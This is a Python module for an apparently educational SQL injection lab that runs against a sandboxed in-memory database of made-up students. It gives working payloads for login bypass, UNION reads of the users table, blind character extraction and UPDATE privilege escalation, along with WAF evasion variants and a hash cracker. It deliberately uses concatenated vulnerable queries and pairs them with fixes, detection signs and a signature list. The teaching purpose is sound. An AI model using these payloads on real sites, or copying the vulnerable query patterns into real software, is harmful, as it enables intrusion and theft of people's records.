"""The SQL injection lab: how the attack works, what the attacker types and gets back, what the victim's server does in the same moment, and what stops it.

The injection is real, and it is safe: every request runs against a throw-away database that lives in memory, is built fresh for that request and holds only made-up
people and products. It can read nothing else (an authoriser lets a query read tables and a short list of harmless functions, nothing that writes, attaches a file or
loops for ever), and it never touches this application's own data. What it shows is the same thing that happens to a real site that builds a query by gluing text together.
"""
import collections
import functools
import hashlib
import re
import sqlite3
import threading
import time
import uuid
from urllib.parse import quote

from . import siem

DEFENCES = {
    "parameterised": {"label": "Parameterised queries", "text": "The query and the typed text travel separately, so typed text is only ever data and can never become part of the query. This one change stops SQL injection."},
    "validation": {"label": "Allow-list input checks", "text": "Reject anything that is not what the field is for, such as a name with quotes and symbols in it. Useful, but only as a second layer: some fields legitimately need odd characters."},
    "waf": {"label": "Web application firewall (signature list)", "text": "Blocks requests that match known attack patterns. It catches careless attackers and is bypassed by a determined one, so it buys time and never replaces fixing the code."},
    "least_privilege": {"label": "A database account that can only read what the page needs", "text": "The search page's account can read the product list and nothing else, so even a successful injection cannot reach people's records. It limits the damage when everything else fails."},
    "errors": {"label": "Generic error pages", "text": "The visitor sees \"something went wrong\", while the real database message goes to the log. It takes away the attacker's easiest feedback but does not stop blind attacks."},
    "hashing": {"label": "Passwords stored as salted slow hashes, checked in code", "text": "A stolen table gives the attacker values that cannot be reversed with a word list, and the login no longer compares passwords inside the query."},
}

WAF = [r"union\s+select", r"or\s+1\s*=\s*1", r"'\s*or\s*'1'\s*=\s*'1", r"--", r";\s*(drop|delete|update|insert)", r"sleep\s*\(", r"information_schema"]
HACKED = hashlib.md5(b"hacked123").hexdigest()  # noqa: S324  (the value an attacker would set, as the weak store keeps it)
ME_ID, ME_NAME = 2, "asha.rao"  # the student the profile page belongs to
VALID = {"profile": {"email": r"^[A-Za-z0-9._@+-]{1,60}$"}, "login": {"username": r"^[A-Za-z0-9._@-]{1,40}$"}, "search": {"q": r"^[A-Za-z0-9 \-]{0,40}$"}, "receipt": {"no": r"^[A-Za-z0-9\-]{1,20}$"}}
WORDLIST = ["password1", "welcome123", "qwerty2024", "college@123", "letmein", "iloveyou", "123456", "admin@123", "summer2026"]
FUNCS = {"lower", "upper", "length", "substr", "substring", "abs", "hex", "count", "group_concat", "sum", "min", "max", "coalesce", "ifnull", "iif", "typeof", "char",
         "unicode", "replace", "instr", "round", "trim", "ltrim", "rtrim", "nullif", "quote", "printf", "avg", "total", "like", "glob"}

USERS = [("admin", "Dr. Meera Iyer", "admin", "registrar@college.edu.example", "admin@123"), ("asha.rao", "Asha Rao", "student", "asha.rao@college.edu.example", "welcome123"),
         ("dev.patel", "Dev Patel", "student", "dev.patel@college.edu.example", "password1"), ("lena.d", "Lena D'Souza", "student", "lena.d@college.edu.example", "qwerty2024"),
         ("omar.k", "Omar Khan", "staff", "omar.k@college.edu.example", "college@123"), ("priya.s", "Priya Shah", "student", "priya.s@college.edu.example", "letmein"),
         ("tom.j", "Tom Joseph", "student", "tom.j@college.edu.example", "iloveyou"), ("nisha.b", "Nisha Bose", "staff", "nisha.b@college.edu.example", "Tr0ub4dor&3x")]
PRODUCTS = [(1, "Engineering mathematics", "Books", 540.0), (2, "Lab coat", "Apparel", 380.0), (3, "Scientific calculator", "Stationery", 899.0), (4, "A4 notebook (pack of 5)", "Stationery", 250.0),
            (5, "Data structures in C", "Books", 610.0), (6, "College hoodie", "Apparel", 1150.0), (7, "Drawing board", "Stationery", 720.0), (8, "Physics practical record", "Books", 190.0)]
RECEIPTS = [(1, "R-1001", "Asha Rao", 42000.0), (2, "R-1002", "Dev Patel", 42000.0), (3, "R-1003", "Lena D'Souza", 38500.0), (4, "R-1004", "Omar Khan", 0.0), (5, "R-1005", "Priya Shah", 42000.0)]

SQL = {
    "login": "SELECT id, username, role FROM users WHERE username = '{u}' AND password = '{p}'",
    "login_h": "SELECT id, username, role, password FROM users WHERE username = '{u}'",
    "search": "SELECT id, name, category, price FROM products WHERE published = 1 AND name LIKE '%{q}%'",
    "receipt": "SELECT id FROM receipts WHERE receipt_no = '{n}'",
    "profile": "UPDATE users SET email = '{e}' WHERE id = {i}",
}
PARAM = {
    "login": ("SELECT id, username, role FROM users WHERE username = ? AND password = ?", None),
    "login_h": ("SELECT id, username, role, password FROM users WHERE username = ?", None),
    "search": ("SELECT id, name, category, price FROM products WHERE published = 1 AND name LIKE ?", None),
    "receipt": ("SELECT id FROM receipts WHERE receipt_no = ?", None),
    "profile": ("UPDATE users SET email = ? WHERE id = ?", None),
}

KITS = {
    "login": {
        "name": "Sign in without a password", "surface": "login", "year": "still in the OWASP top ten",
        "summary": "The sign-in page builds its question to the database by pasting the typed name into the text of the query. Type a name that ends the quote early and comments out the rest, and the password check is never asked.",
        "how": ["Type a single quote into the username box. If the page breaks, the text is going straight into the query.",
                "Work out what the query looks like: a name and a password, joined with AND.",
                "Finish the name early with a quote, then add a comment marker so everything after it, including the password check, is ignored.",
                "The database now asks only \"is there a user called admin?\", the answer is yes, and the page signs you in as them."],
        "code": {"vulnerable": "query = \"SELECT id, username, role FROM users \" \\\n        \"WHERE username = '\" + username + \"' AND password = '\" + hash(password) + \"'\"\nrows = db.execute(query)",
                 "fixed": "rows = db.execute(\n    \"SELECT id, username, role FROM users WHERE username = ? AND password = ?\",\n    (username, hash(password)))"},
        "fields": [{"id": "username", "label": "Username", "placeholder": "asha.rao"}, {"id": "password", "label": "Password", "placeholder": "anything", "secret": True}],
        "hints": [{"say": "Check whether the page is injectable: one quote.", "fields": {"username": "'", "password": "x"}},
                  {"say": "Ask for the admin and ignore the password check by commenting it out.", "fields": {"username": "admin' --", "password": "x"}},
                  {"say": "The classic: make the whole test true. A firewall that lists this exact phrase will block it.", "fields": {"username": "' OR '1'='1' --", "password": "x"}},
                  {"say": "If a firewall blocks the comment marker, close the quote yourself and let the query's own last quote finish the job.", "fields": {"username": "admin' OR 'a'='a", "password": "x"}}],
        "why": "The page trusts what is typed. The attacker never needs to know a password, a flaw in the database or any special tool: just a browser.",
        "signs": ["Sign-ins that succeed with a username containing quotes, spaces or comment markers.", "A burst of failed sign-ins with strange usernames just before one that works.", "Database errors in the application log mentioning \"syntax error near\"."],
        "defences": ["parameterised", "validation", "waf", "hashing", "errors"],
        "techniques": [("T1190", "Exploit public-facing application"), ("T1078", "Valid accounts")],
        "detects": ["web_attack", "sqli_bypass"],
        "victim": {"sees": ["The sign-in page looks and behaves exactly as normal to everyone else.", "Dr. Iyer's account shows nothing unusual. Her password was never used or changed."],
                   "data": ["The admin session: the ability to read and change fee records, student details and notices."],
                   "after": [["Minutes", "Someone signs in as the registrar from a network she has never used."], ["Hours", "Fee records are altered or notices posted in her name."], ["Days", "The college cannot say who did it: the log shows her account."]]},
        "steps": [("Probe for a weak spot", {"username": "'", "password": "x"}, None), ("Comment out the password check", {"username": "admin' --", "password": "x"}, {"username": "admin' OR 'a'='a", "password": "x"})],
    },
    "union": {
        "name": "Read other tables (UNION)", "surface": "search", "year": "behind many of the biggest data leaks",
        "summary": "The bookshop search box pastes your words into a query for products. A UNION lets the attacker bolt a second question on the end, such as \"and also list every username and password\", and the page prints the answers as if they were books.",
        "how": ["Find the weak spot with a quote: an error message confirms the text is part of the query.",
                "Count the columns the page selects, by asking for them in order until the database complains.",
                "Bolt on a UNION SELECT that returns the same number of columns, and ask the database for its list of tables.",
                "Ask for the people table. Its names, e-mails and password values appear in the product list.",
                "Take the password values away and guess them offline with a list of common passwords."],
        "code": {"vulnerable": "query = \"SELECT id, name, category, price FROM products \" \\\n        \"WHERE published = 1 AND name LIKE '%\" + q + \"%'\"\nrows = db.execute(query)",
                 "fixed": "rows = db.execute(\n    \"SELECT id, name, category, price FROM products \"\n    \"WHERE published = 1 AND name LIKE ?\", (\"%\" + q + \"%\",))"},
        "fields": [{"id": "q", "label": "Search the bookshop", "placeholder": "notebook"}],
        "hints": [{"say": "Is it injectable? One quote.", "fields": {"q": "'"}},
                  {"say": "How many columns? Too many gives an error, the right number does not.", "fields": {"q": "x' ORDER BY 9 --"}},
                  {"say": "Four is right.", "fields": {"q": "x' ORDER BY 4 --"}},
                  {"say": "Ask the database what tables it has. Real attackers do exactly this.", "fields": {"q": "x' UNION SELECT 1, name, sql, 4 FROM sqlite_master --"}},
                  {"say": "Now the people. Four columns: id, name, e-mail and password.", "fields": {"q": "x' UNION SELECT id, username, password, email FROM users --"}},
                  {"say": "A firewall that lists \"UNION SELECT\" can be slipped past with a comment between the words.", "fields": {"q": "x' UNION/**/SELECT id, username, password, email FROM users /*"}}],
        "why": "The page prints whatever the query returns. Once the attacker controls the query, every table the database account can read is one request away.",
        "signs": ["Search terms containing UNION, SELECT, ORDER BY or comment markers.", "A search that returns rows that are not products.", "A burst of searches that end in database errors, then one that returns a lot of data.", "A web request that makes the database read a table the page never touches."],
        "defences": ["parameterised", "least_privilege", "validation", "waf", "errors", "hashing"],
        "techniques": [("T1190", "Exploit public-facing application"), ("T1213", "Data from information repositories"), ("T1110.002", "Password cracking")],
        "detects": ["web_attack", "sqli_data_read"],
        "victim": {"sees": ["The bookshop works normally for every other visitor.", "Nothing is deleted or changed, so nobody notices. Most breaches of this kind are discovered by an outsider."],
                   "data": ["Every student's and staff member's name, college e-mail and password value.", "The structure of the database, which tells the attacker what else is worth taking."],
                   "after": [["Minutes", "The table of people is copied out through the search box."], ["Hours", "Weak passwords are cracked offline. This leaves no trace on the college's systems."], ["Days", "Credential stuffing: the same passwords are tried on mail, the portal and other sites."], ["Weeks", "Phishing that uses real names and course details, or the data on sale."]]},
        "steps": [("Probe for a weak spot", {"q": "'"}, None), ("Find how many columns", {"q": "x' ORDER BY 9 --"}, {"q": "x' ORDER BY 9 /*"}), ("Confirm four columns", {"q": "x' ORDER BY 4 --"}, {"q": "x' ORDER BY 4 /*"}),
                  ("List the tables", {"q": "x' UNION SELECT 1, name, sql, 4 FROM sqlite_master --"}, {"q": "x' UNION/**/SELECT 1, name, sql, 4 FROM sqlite_master /*"}),
                  ("Take the people table", {"q": "x' UNION SELECT id, username, password, email FROM users --"}, {"q": "x' UNION/**/SELECT id, username, password, email FROM users /*"})],
    },
    "blind": {
        "name": "Blind: ask yes or no questions", "surface": "receipt", "year": "slower, quieter, and works when nothing is printed",
        "summary": "A fee receipt checker only ever says \"found\" or \"not found\". Nothing from the database is printed, but the attacker can still ask it yes-or-no questions about the secret data, such as \"does the admin's password start with an a?\", and read the answer from which of the two replies comes back.",
        "how": ["Show the box is injectable: a receipt number plus AND 1=1 still says found, plus AND 1=2 says not found.",
                "Ask a question about hidden data: \"is the first letter of the admin's password greater than m?\".",
                "Halve the possibilities each time, so each letter takes about seven requests.",
                "Repeat for every letter. A script does a whole password in a few seconds."],
        "code": {"vulnerable": "query = \"SELECT id FROM receipts WHERE receipt_no = '\" + no + \"'\"\nfound = db.execute(query).fetchone() is not None",
                 "fixed": "found = db.execute(\n    \"SELECT id FROM receipts WHERE receipt_no = ?\", (no,)).fetchone() is not None"},
        "fields": [{"id": "no", "label": "Receipt number", "placeholder": "R-1001"}],
        "hints": [{"say": "A normal receipt: found.", "fields": {"no": "R-1001"}},
                  {"say": "Always true: still found.", "fields": {"no": "R-1001' AND 1=1 --"}},
                  {"say": "Always false: not found. The page is injectable.", "fields": {"no": "R-1001' AND 1=2 --"}},
                  {"say": "Ask about the secret: does the admin's password start with the letter \"a\"?", "fields": {"no": "R-1001' AND substr((SELECT password FROM users WHERE username='admin'),1,1)='a' --"}},
                  {"say": "Slip past a firewall that lists the comment marker.", "fields": {"no": "R-1001' AND substr((SELECT password FROM users WHERE username='admin'),1,1)='a' /*"}}],
        "why": "Hiding the data from the page does not hide it from the query. The attacker only needs one bit of information per request, and a loop supplies as many requests as it takes.",
        "signs": ["Hundreds of near-identical requests that differ by one character.", "Requests to a simple lookup that contain SELECT, SUBSTR or comparison operators.", "One source making an unusually steady stream of requests."],
        "defences": ["parameterised", "least_privilege", "validation", "waf", "hashing"],
        "techniques": [("T1190", "Exploit public-facing application"), ("T1213", "Data from information repositories")],
        "detects": ["web_attack", "sqli_data_read"],
        "victim": {"sees": ["The receipt checker answers \"found\" or \"not found\" as it always did.", "The web server's log fills with hundreds of nearly identical requests from one address. That is the only sign."],
                   "data": ["The admin's password value, one character at a time.", "Anything else the database account can read, by repeating the process."],
                   "after": [["Minutes", "A script walks through the admin's password character by character."], ["Hours", "The attacker signs in as the registrar."], ["Days", "The same method is pointed at every other table."]]},
        "steps": [("Show it is injectable", {"no": "R-1001' AND 1=1 --"}, {"no": "R-1001' AND 1=1 /*"}), ("Ask the database about the secret, letter by letter", {"no": "BLIND"}, None)],
    },
    "update": {
        "name": "Change records (UPDATE)", "surface": "profile", "year": "turns a reader into an editor",
        "summary": "A profile page lets a student change their e-mail address. The page pastes it into an UPDATE. Close the quote early and add more things to set, and the same statement also changes the student's role, or another person's password. The attacker edits the records instead of reading them.",
        "how": ["Find the weak spot with a quote in the e-mail box.",
                "Finish the e-mail early, add a second column to set (role = 'admin') and your own WHERE, then comment out the rest. Without your own WHERE, commenting out the page's one changes every row in the table.",
                "Aim at someone else: add WHERE username = 'admin' and set their password to a value you know, then comment out the page's own WHERE.",
                "Sign in as the administrator with the new password. No flaw in the sign-in was needed: the data was simply rewritten."],
        "code": {"vulnerable": "db.execute(\"UPDATE users SET email = '\" + email + \"' WHERE id = \" + str(me.id))",
                 "fixed": "db.execute(\"UPDATE users SET email = ? WHERE id = ?\", (email, me.id))"},
        "fields": [{"id": "email", "label": "New e-mail address", "placeholder": "asha.rao@college.edu.example"}],
        "hints": [{"say": "A normal change: the e-mail is updated.", "fields": {"email": "asha.new@college.edu.example"}},
                  {"say": "Is it injectable? One quote.", "fields": {"email": "'"}},
                  {"say": "Promote yourself: finish the e-mail, set a second column, add your own WHERE, comment out the rest.", "fields": {"email": "a@b.co', role='admin' WHERE username='asha.rao' --"}},
                  {"say": "Careful: leave out the WHERE and the comment removes the page's own one, so every account in the table is changed. That is how real incidents get big.", "fields": {"email": "a@b.co', role='admin' --"}},
                  {"say": "Take over the administrator: set their password to the MD5 of \"hacked123\", then sign in with it on the first page.", "fields": {"email": "a@b.co', password='" + HACKED + "' WHERE username='admin' --"}},
                  {"say": "A firewall that lists the comment marker can be slipped past with the other comment style.", "fields": {"email": "a@b.co', role='admin' WHERE username='asha.rao' /*"}}],
        "why": "An UPDATE is trusted the same way a SELECT is. The attacker is not reading the database now; they are writing to it, and what they write is trusted by everything that reads it later.",
        "signs": ["A profile change that alters a role or a password column.", "An account whose role changed with no administrator action in the audit log.", "A sign-in by the administrator from a new place just after a profile update by someone else."],
        "defences": ["parameterised", "least_privilege", "validation", "waf", "errors", "hashing"],
        "techniques": [("T1190", "Exploit public-facing application"), ("T1565.001", "Stored data manipulation"), ("T1098", "Account manipulation")],
        "detects": ["web_attack", "sqli_data_write"],
        "victim": {"sees": ["The student sees \"profile updated\". Nothing looks different.", "The administrator's password no longer works, or still works: the attacker chose which."],
                   "data": ["Roles and password values for any account.", "Whatever the elevated accounts can reach."],
                   "after": [["Minutes", "A student's role is silently changed to administrator."], ["Hours", "The attacker signs in as the registrar with the password they set."], ["Days", "Fees, marks or notices are changed under a trusted name."]]},
        "steps": [("Probe for a weak spot", {"email": "'"}, None), ("Promote the student to administrator", {"email": "a@b.co', role='admin' WHERE username='asha.rao' --"}, {"email": "a@b.co', role='admin' WHERE username='asha.rao' /*"}),
                  ("Reset the administrator's password", {"email": "a@b.co', password='" + HACKED + "' WHERE username='admin' --"}, {"email": "a@b.co', password='" + HACKED + "' WHERE username='admin' /*"})],
    },
}


class SqliError(ValueError):
    pass


def catalogue() -> dict:
    kits = []
    for kid, k in KITS.items():
        kits.append({"id": kid, **{f: k[f] for f in ("name", "surface", "year", "summary", "how", "code", "fields", "hints", "why", "signs", "defences", "victim")},
                     "techniques": [{"id": i, "name": n} for i, n in k["techniques"]], "detects": [{"id": r, "title": siem.RULES[r]["title"]} for r in k["detects"]]})
    return {"kits": kits, "defences": DEFENCES, "wordlist": len(WORDLIST)}


# ------------------------------------------------------------------ the throw-away database
def _slow(pw: str, who: str) -> str:
    salt = hashlib.sha256(who.encode()).hexdigest()[:16]
    return f"pbkdf2${salt}${hashlib.pbkdf2_hmac('sha256', pw.encode(), salt.encode(), 3000).hex()}"


def _weak(pw: str) -> str:
    return hashlib.md5(pw.encode()).hexdigest()  # noqa: S324  (the weak store is the point of the demonstration)


def _stored(pw: str, who: str, strong: bool) -> str:
    return _slow(pw, who) if strong else _weak(pw)


@functools.lru_cache(maxsize=2)
def _seed(strong: bool) -> tuple:
    return tuple((i, u, n, r, e, _stored(p, u, strong)) for i, (u, n, r, e, p) in enumerate(USERS, 1))


def _lab(strong: bool) -> sqlite3.Connection:
    c = sqlite3.connect(":memory:", check_same_thread=False)
    c.executescript("CREATE TABLE users (id INTEGER PRIMARY KEY, username TEXT, full_name TEXT, role TEXT, email TEXT, password TEXT);"
                    "CREATE TABLE products (id INTEGER PRIMARY KEY, name TEXT, category TEXT, price REAL, published INTEGER);"
                    "CREATE TABLE receipts (id INTEGER PRIMARY KEY, receipt_no TEXT, student TEXT, amount REAL);")
    c.executemany("INSERT INTO users VALUES (?,?,?,?,?,?)", _seed(strong))
    c.executemany("INSERT INTO products VALUES (?,?,?,?,1)", PRODUCTS)
    c.executemany("INSERT INTO receipts VALUES (?,?,?,?)", RECEIPTS)
    c.commit()
    return c


# A person's own lab database lives in memory for a couple of hours so edits (made in the terminal, in the records table, or through an injected UPDATE) are still
# there on the next request. The scripted replays never use it: they always start from the same seed, so the same inputs give the same answer.
_LABS: "collections.OrderedDict[tuple, dict]" = collections.OrderedDict()
_LABS_LOCK = threading.Lock()


def _persist(who: str, strong: bool) -> dict:
    with _LABS_LOCK:
        lab = _LABS.get((who, strong))
        if lab is None or time.time() - lab["t"] > 7200:
            lab = {"conn": _lab(strong), "lock": threading.RLock(), "t": time.time()}
            _LABS[(who, strong)] = lab
        lab["t"] = time.time()
        _LABS.move_to_end((who, strong))
        while len(_LABS) > 60:
            _LABS.popitem(last=False)
        return lab


def reset_lab(who: str) -> None:
    with _LABS_LOCK:
        for k in [k for k in _LABS if k[0] == who]:
            _LABS.pop(k, None)


class _Use:
    """One connection for one request: a new throw-away one, or the person's own lab database, locked while it is in use."""

    def __init__(self, who: str | None, strong: bool):
        self.who, self.strong, self.lab, self.c = who, strong, None, None

    def __enter__(self) -> sqlite3.Connection:
        if self.who:
            self.lab = _persist(self.who, self.strong)
            self.lab["lock"].acquire()
            self.c = self.lab["conn"]
        else:
            self.c = _lab(self.strong)
        return self.c

    def __exit__(self, *_):
        if self.lab:
            _trust(self.c)
            self.c.set_progress_handler(None, 0)
            self.lab["lock"].release()
        else:
            self.c.close()


def _trust(c: sqlite3.Connection) -> None:
    """Lift the restrictions for the lab's own bookkeeping (not for anything an attacker typed). Python 3.10 cannot clear an authoriser, so this installs one that allows everything."""
    c.set_authorizer(lambda *_a: sqlite3.SQLITE_OK)


def _guard(c: sqlite3.Connection, tables: set | None, update: set | str | None = None) -> None:
    """The authoriser: a query may read tables and call a short list of harmless functions. It may change a column only where `update` says so (a set of
    column names, or "any"). Nothing else is allowed: no attaching a file, no creating or dropping, no loops that never end. A query is stopped after half a second."""
    ok, deny = sqlite3.SQLITE_OK, sqlite3.SQLITE_DENY

    def cb(action, a1, a2, _db, _src):
        if action == sqlite3.SQLITE_SELECT:
            return ok
        if action == sqlite3.SQLITE_READ:
            return ok if tables is None or a1 in tables else deny
        if action == sqlite3.SQLITE_FUNCTION:
            return ok if (a2 or "").lower() in FUNCS else deny
        if action == sqlite3.SQLITE_TRANSACTION:
            return ok if update else deny
        if action == sqlite3.SQLITE_UPDATE:
            if a1 != "users" or a2 == "id":
                return deny
            return ok if update == "any" or (isinstance(update, set) and a2 in update) else deny
        return deny

    c.set_authorizer(cb)
    t0 = time.monotonic()
    c.set_progress_handler(lambda: 1 if time.monotonic() - t0 > 0.5 else 0, 2000)


def _segments(template: str, vals: dict, plain: tuple = ()) -> tuple:
    """The query as the server builds it, split into the developer's text and the typed text (`plain` names values the server supplies itself)."""
    out, sql = [], ""
    for part in re.split(r"(\{\w+\})", template):
        m = re.fullmatch(r"\{(\w+)\}", part)
        if m:
            v = str(vals[m.group(1)])
            out.append({"t": v, "inj": m.group(1) not in plain})
            sql += v
        elif part:
            out.append({"t": part, "inj": False})
            sql += part
    return sql, out


def _verify(row_user: str, typed: str, stored: str, strong: bool) -> bool:
    return stored == _stored(typed, row_user, strong)


def _crack(rows: list) -> list:
    table = {_weak(w): w for w in WORDLIST}
    out = []
    for r in rows:
        for cell in r:
            s = str(cell)
            if re.fullmatch(r"[0-9a-f]{32}", s):
                out.append({"hash": s, "plain": table.get(s)})
            elif s.startswith("pbkdf2$"):
                out.append({"hash": s[:30] + "…", "plain": None, "slow": True})
    return out


def _users(c: sqlite3.Connection) -> dict:
    _trust(c)
    return {r[0]: {"role": r[1], "email": r[2], "password": r[3], "full_name": r[4]} for r in c.execute("SELECT username, role, email, password, full_name FROM users")}


def _changes(before: dict, after: dict) -> list:
    out = []
    for u, row in after.items():
        for col, v in row.items():
            was = before.get(u, {}).get(col)
            if was != v:
                out.append({"user": u, "column": col, "from": was if col != "password" else (was or "")[:12] + "…", "to": v if col != "password" else str(v)[:12] + "…"})
    for u in before:
        if u not in after:
            out.append({"user": u, "column": "(row)", "from": "present", "to": "deleted"})
    return out


# ------------------------------------------------------------------ one request
def attempt(kit_id: str, fields: dict, on: list, who: str | None = None) -> dict:
    """Send one request to the vulnerable page with these defences in place, and report both sides of it. With `who`, it runs against that person's own lab database."""
    kit = KITS.get(kit_id)
    if not kit:
        raise SqliError("Unknown attack.")
    surface = kit["surface"]
    d = {x for x in on if x in kit["defences"]}
    vals = {f["id"]: str(fields.get(f["id"], ""))[:240] for f in kit["fields"]}
    strong = "hashing" in d
    res = {"kit": kit_id, "surface": surface, "fields": vals, "defences": sorted(d), "status": 200, "outcome": "normal", "blocked_by": None, "sql": "", "segments": [], "params": None,
           "error": None, "columns": [], "rows": [], "found": None, "signed_in": None, "leaked": {"rows": 0, "tables": [], "values": 0}, "cracked": [], "log": [], "impact": "", "changes": []}
    path = {"login": "/signin", "search": "/shop/search", "receipt": "/fees/receipt", "profile": "/profile/email"}[surface]
    qname = {"search": "q", "receipt": "no"}.get(surface)
    shown = vals.get("username") or vals.get("q") or vals.get("no") or vals.get("email") or ""
    probe = " ".join(v for k, v in vals.items() if k != "password")
    method = "GET" if qname else "POST"
    log = f'203.0.113.66 - - "{method} {path}{"?" + qname + "=" + quote(shown) if qname else ""}" '
    res["request"] = f"{method} {path}" + (f"?{qname}={quote(shown)}" if qname else "")

    # what is turned away before a query is built
    if "validation" in d:
        for fid, rx in VALID[surface].items():
            if not re.fullmatch(rx, vals.get(fid, "")):
                res.update(status=400, outcome="blocked", blocked_by="validation", error="Invalid input.", log=[log + "400 (input rejected by the allow-list)"],
                           impact="The text was rejected before any query was built. Nothing reached the database.")
                return res
    if "waf" in d and any(re.search(p, probe, re.I) for p in WAF):
        res.update(status=403, outcome="blocked", blocked_by="waf", error="403 Forbidden: request blocked by the firewall.", log=[log + "403 (matched a firewall signature)"],
                   impact="The firewall matched a signature and dropped the request. A rewritten payload may still get through: the flaw is in the code, not in the request.")
        return res

    param = "parameterised" in d
    least = "least_privilege" in d
    key = "login_h" if surface == "login" and strong else surface
    with _Use(who, strong) as c:
        before = _users(c) if surface == "profile" else None
        _guard(c, {"products"} if surface == "search" and least else {"receipts"} if surface == "receipt" and least else {"users"} if surface == "profile" and least else None,
               ({"email"} if least else "any") if surface == "profile" else None)
        try:
            if surface == "login":
                typed = vals.get("password", "")
                sql, seg = _segments(SQL[key], {"u": vals["username"]} if strong else {"u": vals["username"], "p": _weak(typed)}, () if strong else ("p",))
                args = (vals["username"],) if strong else (vals["username"], _weak(typed))
            elif surface == "search":
                sql, seg = _segments(SQL["search"], {"q": vals["q"]})
                args = (f"%{vals['q']}%",)
            elif surface == "receipt":
                sql, seg = _segments(SQL["receipt"], {"n": vals["no"]})
                args = (vals["no"],)
            else:
                sql, seg = _segments(SQL["profile"], {"e": vals["email"], "i": ME_ID}, ("i",))
                args = (vals["email"], ME_ID)
            if param:
                res.update(sql=PARAM[key][0], segments=[{"t": PARAM[key][0], "inj": False}], params=list(args))
                cur = c.execute(PARAM[key][0], args)
            else:
                res.update(sql=sql, segments=seg)
                cur = c.execute(sql)
            cols = [x[0] for x in cur.description or []]
            rows = [list(r) for r in cur.fetchmany(60)]
            if surface == "profile":
                c.commit()
        except (sqlite3.Error, sqlite3.Warning) as e:
            if surface == "profile":
                c.rollback()
            msg = f"{type(e).__name__}: {e}"
            if "not authorized" in str(e).lower() or "prohibited" in str(e).lower():
                msg = "permission denied: this account cannot do that"
                res["blocked_by"] = "least_privilege"
            shown_err = "Something went wrong. Please try again later." if "errors" in d else msg
            res.update(status=500, outcome="error", error=shown_err, log=[log + "500", f"app: database error: {msg}", f"app: query was: {res['sql']}"],
                       impact="The query failed. With detailed errors on, the attacker has just been told how the query is built." if "errors" not in d else
                       "The query failed and the visitor was told nothing useful. The detail is in the log, where the attacker cannot see it.")
            if res["blocked_by"] == "least_privilege":
                res["impact"] = "The database account refused to read or change something the page has no business with. The injection worked, and the damage stopped there."
                res["outcome"] = "blocked"
            return res

        res.update(columns=cols, rows=rows)
        logline = log + "200"
        if surface == "login":
            who_row = rows[0][1] if rows else None
            legit = False
            if rows:
                _trust(c)
                stored = c.execute("SELECT password FROM users WHERE username = ?", (who_row,)).fetchone()
                legit = bool(stored) and _verify(who_row, vals.get("password", ""), stored[0], strong)
            signed = bool(rows) and (legit or not strong)
            res["signed_in"] = {"username": rows[0][1], "role": rows[0][2], "legitimate": legit} if signed else None
            if signed and not legit:
                res.update(outcome="bypassed", impact=f"The page signed the attacker in as {rows[0][1]} ({rows[0][2]}) without the password ever being checked.")
            elif signed:
                res["impact"] = f"A normal sign-in as {rows[0][1]}."
            else:
                res["impact"] = "Sign-in refused." + (" The query returned a row, but the password check in code failed." if rows and strong else "")
            res["rows"] = [r[:3] for r in rows]
            res["columns"] = cols[:3]
        elif surface == "search":
            real = {(p[0], p[1], p[2], p[3]) for p in PRODUCTS}
            extra = [r for r in rows if tuple(r) not in real]
            low = res["sql"].lower() if not param else ""
            tables = sorted({t for t in re.findall(r"\bfrom\s+([a-z_]+)", low) if t != "products"})
            res["extra"] = [tuple(r) not in real for r in rows]  # which of the rows are not products, for the page to mark
            res["leaked"] = {"rows": len(extra), "tables": tables, "values": len(extra) * max(len(cols), 1)}
            if extra:
                res.update(outcome="leaked", cracked=_crack(extra),
                           impact=f"{len(extra)} rows that are not products came back in the page: {', '.join(tables) or 'other data'} from the database, printed as if they were books.")
            else:
                res["impact"] = "The page returned products, as designed."
            logline += f" {len(rows)} rows"
        elif surface == "receipt":
            found = bool(rows)
            res["found"] = found
            res["rows"], res["columns"] = [], []
            _trust(c)
            legit = vals["no"] in {r[0] for r in c.execute("SELECT receipt_no FROM receipts")}
            if found and not legit:
                res.update(outcome="injected", impact="The page said \"found\" for something that is not a receipt number: the attacker's own condition was evaluated by the database.")
            else:
                res["impact"] = "A normal receipt lookup." if found else "No such receipt."
        else:
            ch = _changes(before, _users(c))
            res["changes"] = ch
            res["rows"], res["columns"] = [], []
            bad = [x for x in ch if x["user"] != ME_NAME or x["column"] != "email"]
            if bad:
                res.update(outcome="tampered", leaked={"rows": 0, "tables": ["users"], "values": len(bad)},
                           impact="Records the page should never touch were changed: " + "; ".join(f"{x['user']}.{x['column']} {x['from']} → {x['to']}" for x in bad[:4]) + ".")
            elif ch:
                res["impact"] = "The signed-in student's e-mail was updated, as designed."
            else:
                res["impact"] = "Nothing was changed."
    res["log"] = [logline, f"db: {res['sql']}" + (f"  -- params {args}" if param else "")]
    if res["outcome"] in ("bypassed", "leaked", "tampered"):
        res["log"].append("app: nothing logged as an error. To the application this was a successful request.")
    return res


# ------------------------------------------------------------------ the victim's records, edited by hand
EDITABLE = {"users": ["username", "full_name", "role", "email", "password"], "receipts": ["receipt_no", "student", "amount"], "products": ["name", "category", "price"]}


def records(who: str, strong: bool) -> dict:
    with _Use(who, strong) as c:
        _trust(c)
        out = {t: {"columns": ["id"] + EDITABLE[t], "rows": [list(r) for r in c.execute(f"SELECT id, {', '.join(EDITABLE[t])} FROM {t} ORDER BY id")]} for t in EDITABLE}
    return {"tables": out, "storage": "salted slow hash (pbkdf2)" if strong else "unsalted MD5", "editable": EDITABLE}


def edit(who: str, strong: bool, op: str, table: str, rid: int | None = None, column: str = "", value: str = "", row: dict | None = None) -> dict:
    """Change the victim's data as its administrator would: set one value, add a row or remove one. A password is stored the way the page stores them."""
    if op == "reset":
        reset_lab(who)
        return {"ok": True, "message": "The database is back to its original made-up data."}
    if table not in EDITABLE:
        raise SqliError("No such table.")
    with _Use(who, strong) as c:
        _trust(c)
        if op == "set":
            if column not in EDITABLE[table]:
                raise SqliError("No such column.")
            val = str(value)[:120]
            if table == "users" and column == "password":
                name = c.execute("SELECT username FROM users WHERE id=?", (rid,)).fetchone()
                if not name:
                    raise SqliError("No such row.")
                val = _stored(val, name[0], strong)
            if table == "products" and column == "price" or table == "receipts" and column == "amount":
                try:
                    val = float(val)
                except ValueError:
                    raise SqliError("That needs a number.")
            if not c.execute(f"UPDATE {table} SET {column} = ? WHERE id = ?", (val, rid)).rowcount:
                raise SqliError("No such row.")
        elif op == "add":
            r = {k: str((row or {}).get(k, ""))[:120] for k in EDITABLE[table]}
            if table == "users":
                if not r["username"]:
                    raise SqliError("A user needs a name.")
                r["password"] = _stored(r["password"] or "changeme", r["username"], strong)
                r["role"] = r["role"] or "student"
